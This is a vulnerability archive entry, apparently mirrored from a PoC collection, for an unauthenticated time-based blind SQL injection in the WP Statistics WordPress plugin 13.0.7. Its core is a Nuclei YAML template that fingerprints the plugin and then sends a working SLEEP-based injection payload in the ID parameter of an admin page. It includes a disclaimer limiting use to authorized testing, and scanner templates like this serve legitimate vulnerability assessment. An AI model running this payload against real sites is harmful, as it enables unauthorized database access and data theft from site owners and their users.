---
title: 'wp-statistics-sqli: WordPress WP Statistics Plugin 13.0.7 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: veronalabs
product: WordPress WP Statistics Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-statistics-sqli.yaml
biupoc_url: https://poc.biu.life/ti/JmSmtPkXPA20V7Yl-RI9ysit2sSzFrHkE4och2Auy782PW3BAyQyfBwHuWkH1bXwoWPO_36m6n22ENwrfPrbIx2YTZ48tR5bTiGG-HV2YpKcufxPE8Mawl4g
references:
- https://github.com/Udyz/WP-Statistics-BlindSQL
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wp-statistics-sql-injection-13-0-7
- https://www.exploit-db.com/exploits/49894
- https://www.thesmartscanner.com/vulnerability-list/wordpress-plugin-wp-statistics-13-0-7-time-based-sqli
- https://patchstack.com/database/wordpress/plugin/wp-statistics/vulnerability/wordpress-wp-statistics-plugin-13-0-7-unauthenticated-time-based-blind-sql-injection-sqli-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-statistics/wp-statistics-1307-unauthenticated-sql-injection
- https://www.wordfence.com/blog/2021/05/over-600000-sites-impacted-by-wp-statistics-patch/
- https://nvd.nist.gov/vuln/detail/CVE-2021-24340
- https://www.sentinelone.com/vulnerability-database/cve-2022-4230/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-statistics-plugin-1308-sqli-vulnerability_12401
---

# wp-statistics-sqli: WordPress WP Statistics Plugin 13.0.7 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JmSmtPkXPA20V7Yl-RI9ysit2sSzFrHkE4och2Auy782PW3BAyQyfBwHuWkH1bXwoWPO_36m6n22ENwrfPrbIx2YTZ48tR5bTiGG-HV2YpKcufxPE8Mawl4g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress WP Statistics Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Plugin WP Statistics 13.0.7 contains an unauthenticated Time based SQL injection vulnerability. The plugin does not sanitize and escape the id parameter before using it in a SQL statement, leading to an unauthenticated blind SQL injection. An attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: wp-statistics-sqli

info:
  name: WordPress WP Statistics Plugin 13.0.7 - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    WordPress Plugin WP Statistics 13.0.7  contains an unauthenticated Time based SQL injection vulnerability. The plugin does not sanitize and escape the id parameter before using it in a SQL statement, leading to an unauthenticated blind SQL injection. An attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.exploit-db.com/exploits/49894
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-statistics-sql-injection-13-0-7/
    - https://www.wordfence.com/blog/2021/05/over-600000-sites-impacted-by-wp-statistics-patch/
    - https://wordpress.org/plugins/wp-statistics/
  classification:
    cpe: cpe:2.3:a:veronalabs:wp_statistics:*:*:*:*:wordpress:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    vendor: veronalabs
    product: wp_statistics
    publicwww-query: /wp-content/plugins/wp-statistics/
  tags: time-based-sqli,sqli,unauth,exploitdb,wp-statistics,wp-plugin,wordpress,wp,vuln
flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/wp-statistics/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        words:
          - 'WP Statistics'
        internal: true

  - raw:
      - |
        @timeout: 20s
        GET /wp-admin/admin.php?page=wps_pages_page&type=1&ID=1+AND+(SELECT+*+from+(select+SLEEP(7))a) HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'status_code == 500'
        condition: and
# digest: 4a0a00473045022100fea61ef0415b3551fa0d968e5978e019900a76565d18e243c602433b595ebbf50220571407d6877cc599061be40272b5a2cbf68aa522c27428ef023bcb2c96ef01f7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-statistics-sqli-wordpress-wp-statistics-plugin-13-0-7-sql-injection.yaml`](../../pocs/2025/2025_wp-statistics-sqli-wordpress-wp-statistics-plugin-13-0-7-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-statistics-sqli.yaml
- https://github.com/Udyz/WP-Statistics-BlindSQL
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wp-statistics-sql-injection-13-0-7
- https://www.exploit-db.com/exploits/49894
- https://www.thesmartscanner.com/vulnerability-list/wordpress-plugin-wp-statistics-13-0-7-time-based-sqli
- https://patchstack.com/database/wordpress/plugin/wp-statistics/vulnerability/wordpress-wp-statistics-plugin-13-0-7-unauthenticated-time-based-blind-sql-injection-sqli-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-statistics/wp-statistics-1307-unauthenticated-sql-injection
- https://www.wordfence.com/blog/2021/05/over-600000-sites-impacted-by-wp-statistics-patch/
- https://nvd.nist.gov/vuln/detail/CVE-2021-24340
- https://www.sentinelone.com/vulnerability-database/cve-2022-4230/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-statistics-plugin-1308-sqli-vulnerability_12401
